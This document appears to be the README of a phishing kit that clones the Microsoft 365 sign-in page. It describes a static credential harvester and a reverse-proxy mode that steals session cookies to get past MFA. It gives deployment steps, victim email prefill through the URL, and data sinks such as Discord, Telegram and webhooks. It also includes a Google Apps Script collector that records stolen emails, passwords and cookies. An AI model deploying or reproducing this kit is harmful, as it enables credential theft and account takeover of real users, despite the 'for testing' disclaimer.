# M365 Sign-in Clone

Replica of the Microsoft 365 / Entra ID sign-in flow, in two deployment modes.

| | Static | Proxy |
|---|---|---|
| Host | GitHub Pages | Cloudflare Workers |
| Credentials | yes | yes |
| Fingerprint | yes | yes |
| Cookies | no | yes, incl. `HttpOnly` |
| Survives MFA | no | yes |
| Files | `index.html`, `assets/` | `worker/` |

Use static for a quick credential harvester. Use the proxy when the targets
have MFA and you need the session itself.

Microsoft, Office 365 and the logo are Microsoft trademarks. This is an
unofficial replica for testing.

---

## Static mode

### Deploy
1. Edit the `CONFIG` block at the top of `assets/app.js`.
2. Push. Settings → Pages → Source: `Deploy from a branch` → `main` → `/ (root)`.
3. Live at `https://<user>.github.io/<repo>/`.

### Prefill
    https://<user>.github.io/<repo>/#victim@contoso.com

Fills the email field and strips the hash. `%40` and `#/` forms also work.

### Sinks
| `CONFIG.endpoint` target | Notes |
|---|---|
| Webhook.site | Fastest test, expires in 7 days |
| Discord webhook | `discordWebhook`; truncates at 2000 chars |
| Telegram bot | `telegram`; truncates at 4000 chars |
| Google Apps Script | Use `mode: "text"` — avoids the CORS preflight |
| Cloudflare Worker / Supabase / VPS | Any endpoint that returns CORS headers |

Apps Script collector:

```js
function doPost(e) {
  const d = JSON.parse(e.postData.contents);
  SpreadsheetApp.getActiveSheet()
    .appendRow([new Date(), d.email, d.password, d.cookies, d.userAgent, d.timezone]);
  return ContentService.createTextOutput("ok");
}
